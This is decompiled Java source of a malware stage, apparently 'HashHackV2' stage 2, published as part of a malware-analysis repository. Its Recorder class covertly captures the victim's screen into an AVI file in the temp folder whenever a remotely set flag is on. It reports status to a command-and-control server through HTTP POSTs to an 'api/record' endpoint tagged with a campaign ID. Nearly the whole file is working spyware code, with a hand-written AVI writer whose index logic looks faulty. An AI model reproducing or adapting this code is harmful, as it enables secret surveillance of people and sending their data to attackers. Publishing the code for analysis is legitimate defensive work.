/*
 * DECOMPILER-DERIVED SOURCE - HashHackV2 stage 2 (dev.jnic.rt)
 * Cleaned CFR 0.152 output of the shipped class; behavior is byte-faithful.
 * Encrypted string constants are shown as Strings.get("KEY") calls - the
 * plaintext of every key is in Strings.java / strings_decoded.txt.
 * See README.md stage-2 section for behavior documentation.
 */
/*
 * Decompiled with CFR 0.152.
 */
package dev.jnic.rt;

import dev.jnic.rt.Features;
import dev.jnic.rt.Main;
import java.awt.Graphics2D;
import java.awt.Rectangle;
import java.awt.RenderingHints;
import java.awt.Robot;
import java.awt.Toolkit;
import java.awt.image.BufferedImage;
import java.io.IOException;
import java.io.RandomAccessFile;
import java.net.URI;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.nio.file.Path;
import java.time.Duration;
import java.time.LocalDateTime;
import java.time.format.DateTimeFormatter;

final class Recorder {
    private static final int FPS = 10;
    private static final int MAX_W = 960;

    private Recorder() {
    }

    static void run(String c2, String campaign) {
        Robot robot;
        try {
            robot = new Robot();
        }
        catch (Throwable t) {
            return;
        }
        Rectangle screen = new Rectangle(Toolkit.getDefaultToolkit().getScreenSize());
        AviWriter writer = null;
        Path out = null;
        while (true) {
            try {
                while (true) {
                    boolean rec;
                    boolean bl = rec = Features.master && Features.record;
                    if (rec && writer == null) {
                        int w = Math.min(960, screen.width);
                        int h = screen.height * w / screen.width;
                        out = Path.of(System.getProperty("java.io.tmpdir"), "hh-rec-" + LocalDateTime.now().format(DateTimeFormatter.ofPattern("yyyyMMdd-HHmmss")) + ".avi");
                        writer = new AviWriter(out, w, h, 10);
                        Recorder.report(c2, campaign, "recording: " + String.valueOf(out.getFileName()));
                    } else if (!rec && writer != null) {
                        writer.close();
                        writer = null;
                        Recorder.report(c2, campaign, "saved: " + String.valueOf(out == null ? "?" : out.getFileName()));
                    }
                    if (writer != null) {
                        BufferedImage img = robot.createScreenCapture(screen);
                        if (img.getWidth() > 960) {
                            int nw = 960;
                            int nh = screen.height * nw / screen.width;
                            BufferedImage bi = new BufferedImage(nw, nh, 1);
                            Graphics2D g = bi.createGraphics();
                            g.setRenderingHint(RenderingHints.KEY_INTERPOLATION, RenderingHints.VALUE_INTERPOLATION_BILINEAR);
                            g.drawImage(img, 0, 0, nw, nh, null);
                            g.dispose();
                            img = bi;
                        }
                        writer.add(Main.toJpeg(img, 0.5f));
                        Thread.sleep(100L);
                        continue;
                    }
                    Thread.sleep(1000L);
                }
            }
            catch (Throwable ignored) {
                try {
                    Thread.sleep(1000L);
                }
                catch (InterruptedException e) {
                    return;
                }
            }
        }
    }

    private static void report(String c2, String campaign, String text) {
        try {
            HttpRequest req = HttpRequest.newBuilder(URI.create(Features.base(c2) + "api/record?campaign=" + Features.enc(campaign))).header("Content-Type", "text/plain; charset=utf-8").POST(HttpRequest.BodyPublishers.ofString(text, StandardCharsets.UTF_8)).timeout(Duration.ofSeconds(8L)).build();
            Features.HTTP.send(req, HttpResponse.BodyHandlers.discarding());
        }
        catch (Throwable throwable) {
            // empty catch block
        }
    }

    private static final class AviWriter
    implements AutoCloseable {
        private final RandomAccessFile raf;
        private final int w;
        private final int h;
        private final int fps;
        private final long riffSizePos;
        private final long hdrlSizePos;
        private final long strlSizePos;
        private final long moviSizePos;
        private long frames = 0L;

        AviWriter(Path file, int w, int h, int fps) throws IOException {
            this.raf = new RandomAccessFile(file.toFile(), "rw");
            this.w = w;
            this.h = h;
            this.fps = fps;
            this.raf.setLength(0L);
            this.raf.writeBytes("RIFF");
            this.riffSizePos = this.raf.getFilePointer();
            this.raf.writeInt(0);
            this.raf.writeBytes("AVI ");
            this.raf.writeBytes("LIST");
            this.hdrlSizePos = this.raf.getFilePointer();
            this.raf.writeInt(0);
            this.raf.writeBytes("hdrl");
            this.raf.writeBytes("avih");
            this.raf.writeInt(56);
            this.raf.writeInt(1000000 / fps);
            this.raf.writeInt(0);
            this.raf.writeInt(0);
            this.raf.writeInt(16);
            this.raf.writeInt(0);
            this.raf.writeInt(0);
            this.raf.writeInt(1);
            this.raf.writeInt(0);
            this.raf.writeInt(w);
            this.raf.writeInt(h);
            this.raf.writeInt(0);
            this.raf.writeInt(0);
            this.raf.writeInt(0);
            this.raf.writeInt(0);
            this.raf.writeBytes("LIST");
            this.strlSizePos = this.raf.getFilePointer();
            this.raf.writeInt(0);
            this.raf.writeBytes("strl");
            this.raf.writeBytes("strh");
            this.raf.writeInt(56);
            this.raf.writeBytes("vids");
            this.raf.writeBytes("MJPG");
            this.raf.writeInt(0);
            this.raf.writeInt(0);
            this.raf.writeInt(0);
            this.raf.writeInt(1);
            this.raf.writeInt(fps);
            this.raf.writeInt(0);
            this.raf.writeInt(0);
            this.raf.writeInt(0);
            this.raf.writeInt(0);
            this.raf.writeInt(0);
            this.raf.writeInt(0);
            this.raf.writeInt(0);
            this.raf.writeInt(0);
            this.raf.writeInt(-1);
            this.raf.writeBytes("strf");
            this.raf.writeInt(40);
            this.raf.writeInt(40);
            this.raf.writeInt(w);
            this.raf.writeInt(h);
            this.raf.writeShort(1);
            this.raf.writeShort(24);
            this.raf.writeBytes("MJPG");
            this.raf.writeInt(w * h * 3);
            this.raf.writeInt(0);
            this.raf.writeInt(0);
            this.raf.writeInt(0);
            this.raf.writeInt(0);
            this.raf.writeBytes("LIST");
            this.moviSizePos = this.raf.getFilePointer();
            this.raf.writeInt(0);
            this.raf.writeBytes("movi");
        }

        void add(byte[] jpeg) throws IOException {
            this.raf.writeBytes("00dc");
            this.raf.writeInt(jpeg.length);
            this.raf.write(jpeg);
            if ((jpeg.length & 1) == 1) {
                this.raf.write(0);
            }
            ++this.frames;
        }

        @Override
        public void close() throws IOException {
            long moviEnd = this.raf.getFilePointer();
            this.raf.writeBytes("idx1");
            long idxPos = this.raf.getFilePointer();
            this.raf.writeInt((int)(this.frames * 16L));
            long offset = 4L;
            for (long i = 0L; i < this.frames; ++i) {
                this.raf.writeBytes("00dc");
                this.raf.writeInt(16);
                this.raf.writeInt((int)offset);
                this.raf.writeInt(0);
                offset += 0L;
            }
            long end = this.raf.getFilePointer();
            this.raf.seek(this.moviSizePos);
            this.raf.writeInt((int)(moviEnd - this.moviSizePos - 4L));
            this.raf.seek(this.strlSizePos);
            this.raf.writeInt((int)(moviEnd - this.strlSizePos - 4L));
            this.raf.seek(this.hdrlSizePos);
            this.raf.writeInt((int)(this.moviSizePos - this.hdrlSizePos - 4L));
            this.raf.seek(this.riffSizePos);
            this.raf.writeInt((int)(end - this.riffSizePos - 4L));
            this.raf.close();
        }
    }
}

